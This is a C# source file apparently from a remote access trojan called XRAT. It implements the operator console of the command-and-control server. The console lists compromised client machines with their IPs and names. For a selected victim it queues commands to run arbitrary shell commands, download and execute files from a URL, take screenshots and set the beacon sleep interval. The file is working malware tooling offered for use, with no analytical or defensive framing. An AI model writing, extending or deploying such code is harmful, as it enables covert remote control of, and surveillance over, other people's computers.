using System;
using System.Collections.Generic;
using System.Linq;
using System.Threading;
//using XRAT.Server.Services;

namespace XRAT.Server.UI
{
    public class CommandLineInterface
    {
        private bool _isRunning;
        private readonly ClientManager _clientManager;
        private readonly CommandManager _commandManager;
        private string _selectedClientId = "";

        public CommandLineInterface(ClientManager clientManager, CommandManager commandManager)
        {
            _clientManager = clientManager;
            _commandManager = commandManager;
        }

        public void Start()
        {
            _isRunning = true;
            
            // 优化控制台显示
            Console.CursorVisible = true;
            Console.TreatControlCAsInput = false;
            
            var commandThread = new Thread(CommandLoop)
            {
                IsBackground = true,
                Name = "CommandLineInterface"
            };
            commandThread.Start();
        }

        public void Stop()
        {
            _isRunning = false;
        }

        private void CommandLoop()
        {
            while (_isRunning)
            {
                try
                {
                    if (string.IsNullOrEmpty(_selectedClientId))
                    {
                        Console.WriteLine();
                        Console.ForegroundColor = ConsoleColor.Magenta;
                        Console.Write("XRat> ");
                        Console.ResetColor();
                    }
                    else
                    {
                        Console.WriteLine();
                        Console.ForegroundColor = ConsoleColor.Magenta;
                        Console.Write($"XRat[{_selectedClientId}]> ");
                        Console.ResetColor();
                    }

                    var input = ReadLineWithTabCompletion();
                    ProcessCommand(input);
                }
                catch (Exception ex)
                {
                    Logger.Instance.Error($"Error in command loop: {ex.Message}");
                }
            }
        }

        private string ReadLineWithTabCompletion()
        {
            var input = "";
            var cursorPosition = 0;
            ConsoleKeyInfo keyInfo;

            while ((keyInfo = Console.ReadKey(true)).Key != ConsoleKey.Enter)
            {
                if (keyInfo.Key == ConsoleKey.Tab)
                {
                    var suggestions = GetCommandSuggestions(input);
                    if (suggestions.Length > 0)
                    {
                        // Clear current line
                        Console.Write("\r" + new string(' ', Console.WindowWidth - 1) + "\r");
                        
                        // Set correct color for prompt
                        Console.ForegroundColor = ConsoleColor.Magenta;
                        Console.Write(string.IsNullOrEmpty(_selectedClientId) ? "XRat> " : $"XRat[{_selectedClientId}]> ");
                        Console.ResetColor();

                        // Use first suggestion
                        input = suggestions[0];
                        cursorPosition = input.Length;
                        Console.Write(input);
                    }
                }
                else if (keyInfo.Key == ConsoleKey.Backspace && cursorPosition > 0)
                {
                    input = input.Remove(cursorPosition - 1, 1);
                    cursorPosition--;
                    Console.Write("\b \b");
                }
                else if (keyInfo.Key == ConsoleKey.LeftArrow && cursorPosition > 0)
                {
                    cursorPosition--;
                    Console.Write("\b");
                }
                else if (keyInfo.Key == ConsoleKey.RightArrow && cursorPosition < input.Length)
                {
                    cursorPosition++;
                    Console.Write(input[cursorPosition - 1]);
                }
                else if (!char.IsControl(keyInfo.KeyChar))
                {
                    input = input.Insert(cursorPosition, keyInfo.KeyChar.ToString());
                    cursorPosition++;
                    Console.Write(keyInfo.KeyChar);
                }
            }

            Console.WriteLine();
            return input;
        }

        private string[] GetCommandSuggestions(string input)
        {
            var commands = new[] { "list", "help", "return", "cmd", "download", "screenshot", "sleep", "clear", "exit" };
            var shortCommands = new[] { "l", "h", "r", "c", "d", "s", "sl", "cl", "e" };

            var suggestions = new List<string>();

            // Check full commands
            foreach (var cmd in commands)
            {
                if (cmd.StartsWith(input.ToLower()))
                {
                    suggestions.Add(cmd);
                }
            }

            // Check short commands
            foreach (var cmd in shortCommands)
            {
                if (cmd.StartsWith(input.ToLower()))
                {
                    suggestions.Add(cmd);
                }
            }

            return suggestions.ToArray();
        }

        private string ExpandCommandShortcut(string cmd)
        {
            switch (cmd)
            {
                case "l": return "list";
                case "h": return "help";
                case "r": return "return";
                case "c": return "cmd";
                case "d": return "download";
                case "s": return "screenshot";
                case "sl": return "sleep";
                case "cl": return "clear";
                case "e": return "exit";
                default: return cmd;
            }
        }

        private void ProcessCommand(string command)
        {
            if (string.IsNullOrEmpty(command)) return;

            var parts = command.Split(' ');
            var cmd = parts[0].ToLower();

            // Handle command shortcuts
            cmd = ExpandCommandShortcut(cmd);

            switch (cmd)
            {
                case "help":
                    ShowHelp();
                    break;
                case "list":
                    ShowClients();
                    break;
                case "return":
                    _selectedClientId = "";
                    Console.ForegroundColor = ConsoleColor.Blue;
                    Console.WriteLine("[*] Returned to client list");
                    Console.ResetColor();
                    break;
                case "cmd":
                    if (!string.IsNullOrEmpty(_selectedClientId) && parts.Length > 1)
                    {
                        var cmdToExecute = command.Substring(4);
                        var commandJson = new SimpleJson();
                        commandJson.Set("command", cmdToExecute);
                        commandJson.Set("id", DateTime.Now.Ticks.ToString());
                        commandJson.Set("clientId", _selectedClientId);
                        _commandManager.AddCommand(_selectedClientId, commandJson);
                        Console.WriteLine();
                        Console.ForegroundColor = ConsoleColor.Green;
                        Console.WriteLine($"[*] Command sent: {cmdToExecute}");
                        Console.ResetColor();
                    }
                    else
                    {
                        Console.ForegroundColor = ConsoleColor.Red;
                        Console.WriteLine("[*] No client selected or no command provided");
                        Console.ResetColor();
                    }
                    break;
                case "download":
                    if (!string.IsNullOrEmpty(_selectedClientId) && parts.Length > 1)
                    {
                        var url = parts[1];
                        var commandJson = new SimpleJson();
                        commandJson.Set("command", "download");
                        commandJson.Set("url", url);
                        commandJson.Set("id", DateTime.Now.Ticks.ToString());
                        commandJson.Set("clientId", _selectedClientId);
                        _commandManager.AddCommand(_selectedClientId, commandJson);
                        Console.WriteLine();
                        Console.ForegroundColor = ConsoleColor.Cyan;
                        Console.WriteLine($"[*] Download command sent: {url}");
                        Console.ResetColor();
                    }
                    else
                    {
                        Console.ForegroundColor = ConsoleColor.Red;
                        Console.WriteLine("[*] No client selected or no URL provided");
                        Console.ResetColor();
                    }
                    break;
                case "screenshot":
                    if (!string.IsNullOrEmpty(_selectedClientId))
                    {
                        var commandJson = new SimpleJson();
                        commandJson.Set("command", "screenshot");
                        commandJson.Set("id", DateTime.Now.Ticks.ToString());
                        commandJson.Set("clientId", _selectedClientId);
                        _commandManager.AddCommand(_selectedClientId, commandJson);
                        Console.WriteLine();
                        Console.ForegroundColor = ConsoleColor.Magenta;
                        Console.WriteLine("[*] Screenshot command sent");
                        Console.ResetColor();
                    }
                    else
                    {
                        Console.ForegroundColor = ConsoleColor.Red;
                        Console.WriteLine("[*] No client selected");
                        Console.ResetColor();
                    }
                    break;
                case "sleep":
                    if (!string.IsNullOrEmpty(_selectedClientId) && parts.Length > 1)
                    {
                        if (int.TryParse(parts[1], out var seconds))
                        {
                            if (seconds > 0 && seconds <= 300) // 限制在1-300秒之间
                            {
                                var commandJson = new SimpleJson();
                                commandJson.Set("command", $"sleep:{seconds}");
                                commandJson.Set("id", DateTime.Now.Ticks.ToString());
                                commandJson.Set("clientId", _selectedClientId);
                                _commandManager.AddCommand(_selectedClientId, commandJson);
                                Console.WriteLine();
                                Console.ForegroundColor = ConsoleColor.DarkGreen;
                                Console.WriteLine($"[*] Sleep time set to {seconds} seconds for client {_selectedClientId}");
                                Console.ResetColor();
                            }
                            else
                            {
                                Console.ForegroundColor = ConsoleColor.Red;
                                Console.WriteLine("[*] Sleep time must be between 1 and 300 seconds");
                                Console.ResetColor();
                            }
                        }
                        else
                        {
                            Console.ForegroundColor = ConsoleColor.Red;
                            Console.WriteLine("[*] Invalid sleep time format");
                            Console.ResetColor();
                        }
                    }
                    else
                    {
                        Console.ForegroundColor = ConsoleColor.Red;
                        Console.WriteLine("[*] No client selected or no sleep time provided");
                        Console.ResetColor();
                    }
                    break;
                case "clear":
                    Console.Clear();
                    break;
                case "exit":
                    _isRunning = false;
                    Environment.Exit(0);
                    break;
                default:
                    SelectClient(cmd);
                    break;
            }
        }

        private void SelectClient(string clientIdStr)
        {
            var clients = _clientManager.GetConnectedClients();

            if (int.TryParse(clientIdStr, out var clientIndex))
            {
                if (clientIndex >= 0 && clientIndex < clients.Count)
                {
                    var client = clients[clientIndex];
                    _selectedClientId = client.ClientId;
                    Console.WriteLine();
                    Console.ForegroundColor = ConsoleColor.Green;
                    Console.WriteLine($"[*] Selected client: {client.Name} ({client.Ip})");
                    Console.ResetColor();
                    return;
                }
            }

            Console.WriteLine();
            Console.ForegroundColor = ConsoleColor.Red;
            Console.WriteLine("[*] Invalid client ID. Use 'list' to see available clients.");
            Console.ResetColor();
        }

        private void ShowHelp()
        {
            Console.ForegroundColor = ConsoleColor.Cyan;
            Console.WriteLine("+-------------------------------------------------------------------------------------------+");
            Console.WriteLine("|                                    Help Menu                                              |");
            Console.WriteLine("+-------------------------------------------------------------------------------------------+");
            Console.ResetColor();

            Console.ForegroundColor = ConsoleColor.Green;
            Console.WriteLine("| [ list/l ]         => Show connected clients                                              |");
            Console.WriteLine("| [ ID ]             => Select client (e.g.: enter client ID or index to select client)     |");
            Console.WriteLine("| [ return/r ]       => Return to client list (when client selected)                        |");
            Console.WriteLine("| [ cmd/c ]          => Execute command on client                                           |");
            Console.WriteLine("| [ download/d ]     => Download and execute file from URL                                  |");
            Console.WriteLine("| [ screenshot/s ]   => Take screenshot                                                     |");
            Console.WriteLine("| [ sleep/sl ]       => Set sleep time (seconds)                                            |");
            Console.WriteLine("| [ clear/cl ]       => Clear screen                                                        |");
            Console.WriteLine("| [ exit/e ]         => Exit server                                                         |");
            Console.WriteLine("+-------------------------------------------------------------------------------------------+");
            Console.WriteLine("| Usage Examples:                                                                           |");
            Console.WriteLine("|   list/l                  # View connected clients                                        |");
            Console.WriteLine("|   l                       # Short form to view clients                                    |");
            Console.WriteLine("|   0                       # Select first client                                           |");
            Console.WriteLine("|   cmd dir                 # Execute dir command                                           |");
            Console.WriteLine("|   sleep 5                 # Set client sleep time to 5 seconds                            |");
            Console.WriteLine("|   screenshot/s            # Take screenshot                                               |");
            Console.WriteLine("|   return/r                # Return to client list                                         |");
            Console.WriteLine("| Press Tab for command auto-completion                                                     |");
            Console.ResetColor();

            Console.ForegroundColor = ConsoleColor.Cyan;
            Console.WriteLine("+-------------------------------------------------------------------------------------------+");
            Console.ResetColor();
        }

        private void ShowClients()
        {
            var clients = _clientManager.GetConnectedClients();
            if (clients.Count == 0)
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine("[*] No clients connected");
                Console.ResetColor();
                return;
            }

            Console.WriteLine();
            Console.ForegroundColor = ConsoleColor.Green;
            Console.WriteLine("[*] Connected clients:");
            Console.ResetColor();

            Console.ForegroundColor = ConsoleColor.Cyan;
            Console.WriteLine("┌─────────────────────────────────────────────────────────────────────────────────────────────────────────────┐");
            Console.WriteLine("│ # │ ID                    │ IP Address        │ Computer Name    │ Last Seen    │ Status");
            Console.WriteLine("├─────────────────────────────────────────────────────────────────────────────────────────────────────────────┤");
            Console.ResetColor();

            var index = 0;
            foreach (var client in clients)
            {
                var id = client.ClientId.Length > 20 ? client.ClientId.Substring(0, 17) + "..." : client.ClientId.PadRight(20);
                var ip = client.Ip.Length > 15 ? client.Ip.Substring(0, 12) + "..." : client.Ip.PadRight(15);
                var name = client.Name.Length > 15 ? client.Name.Substring(0, 12) + "..." : client.Name.PadRight(15);
                var time = client.LastSeen.ToString("HH:mm:ss").PadRight(11);
                
                Console.Write($"│ {index.ToString().PadLeft(2)} │ {id} │ {ip} │ {name} │ {time} │ ");
                
                if (client.Connected)
                {
                    Console.ForegroundColor = ConsoleColor.Green;
                    Console.WriteLine("Online".PadRight(9));
                }
                else
                {
                    Console.ForegroundColor = ConsoleColor.Red;
                    Console.WriteLine("Offline".PadRight(9));
                }
                Console.ResetColor();
                index++;
            }

            Console.ForegroundColor = ConsoleColor.Cyan;
            Console.WriteLine("└─────────────────────────────────────────────────────────────────────────────────────────────────────────────┘");
            Console.ResetColor();
        }
    }
}
